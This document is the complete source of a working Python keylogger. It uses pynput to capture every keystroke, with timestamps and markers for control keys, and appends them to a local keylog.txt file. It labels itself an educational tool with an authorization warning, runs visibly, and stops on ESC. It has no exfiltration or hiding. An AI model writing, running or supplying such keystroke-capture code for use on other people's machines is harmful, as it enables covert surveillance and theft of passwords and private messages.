import time
import os
import sys
from datetime import datetime
from pynput import keyboard

# File path for storing logs in the workspace directory
LOG_FILE = "keylog.txt"

# Buffer to store keystrokes in memory for cleaner formatting (handling Backspaces)
keystroke_buffer = []

def write_to_log(text):
    """Appends text to the log file, ensuring it is flushed immediately."""
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(text)
            f.flush()
    except Exception as e:
        print(f"\n[Error writing to file]: {e}", file=sys.stderr)

def format_timestamp():
    """Returns a formatted timestamp string."""
    return f"\n[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] "

def flush_buffer():
    """Flushes the current in-memory keystroke buffer to the log file."""
    global keystroke_buffer
    if keystroke_buffer:
        content = "".join(keystroke_buffer)
        write_to_log(content)
        keystroke_buffer.clear()

def on_press(key):
    """Callback function triggered on each key press event."""
    global keystroke_buffer
    try:
        # Check if the key has a character representation (standard letters, numbers, symbols)
        if hasattr(key, 'char') and key.char is not None:
            keystroke_buffer.append(key.char)
        else:
            # Handle special/control keys
            if key == keyboard.Key.space:
                flush_buffer()
                write_to_log(" ")
            elif key == keyboard.Key.enter:
                flush_buffer()
                # On Enter, we write a newline followed by the new timestamp
                write_to_log("\n" + format_timestamp())
            elif key == keyboard.Key.backspace:
                # If there are characters in the buffer, remove the last typed character
                if keystroke_buffer:
                    keystroke_buffer.pop()
                else:
                    # Otherwise write a marker indicating backspace was pressed on empty buffer
                    write_to_log("[BACKSPACE]")
            elif key == keyboard.Key.tab:
                flush_buffer()
                write_to_log("[TAB]")
            elif key in [keyboard.Key.shift, keyboard.Key.shift_r, keyboard.Key.shift_l]:
                # Ignore shift keys because character case is already resolved in key.char
                pass
            elif key == keyboard.Key.esc:
                # Stop listener when ESC is pressed
                flush_buffer()
                write_to_log("\n" + format_timestamp() + "[Keylogger Stopped via ESC]\n")
                print("\n[INFO] ESC key pressed. Stopping keylogger listener...")
                return False
            else:
                # Log other control keys (e.g. CTRL, ALT, CAPS_LOCK, Arrow keys, etc.)
                flush_buffer()
                key_name = str(key).replace("Key.", "").upper()
                write_to_log(f"[{key_name}]")
    except Exception as e:
        print(f"\n[Error in key press handler]: {e}", file=sys.stderr)

if __name__ == "__main__":
    # Display welcome banner and legal warning
    print("=" * 65)
    print("                SIMPLE KEYLOGGER - EDUCATIONAL TOOL")
    print("=" * 65)
    print("WARNING: This keylogger is designed for educational/testing purposes.")
    print("Ensure you have explicit authorization before monitoring keystrokes.")
    print("=" * 65)
    print(f"Log Output Path: {os.path.abspath(LOG_FILE)}")
    print("Controls:        Press ESC to stop OR Ctrl+C in this terminal.")
    print("=" * 65)
    print("[STATUS] Keylogger is active. Monitoring keystrokes...")

    # Write startup log header
    write_to_log(f"\n\n{'='*65}\n")
    write_to_log(format_timestamp() + "[Keylogger Session Started]\n")
    write_to_log(f"{'='*65}\n")

    try:
        # Initialize and run keyboard listener in blocking mode
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\n[INFO] Keyboard interrupt (Ctrl+C) detected.")
    finally:
        # Ensure buffer is flushed before exiting
        flush_buffer()
        write_to_log("\n" + format_timestamp() + "[Keylogger Session Ended]\n")
        print("[STATUS] Keylogger stopped. Logs successfully saved.")
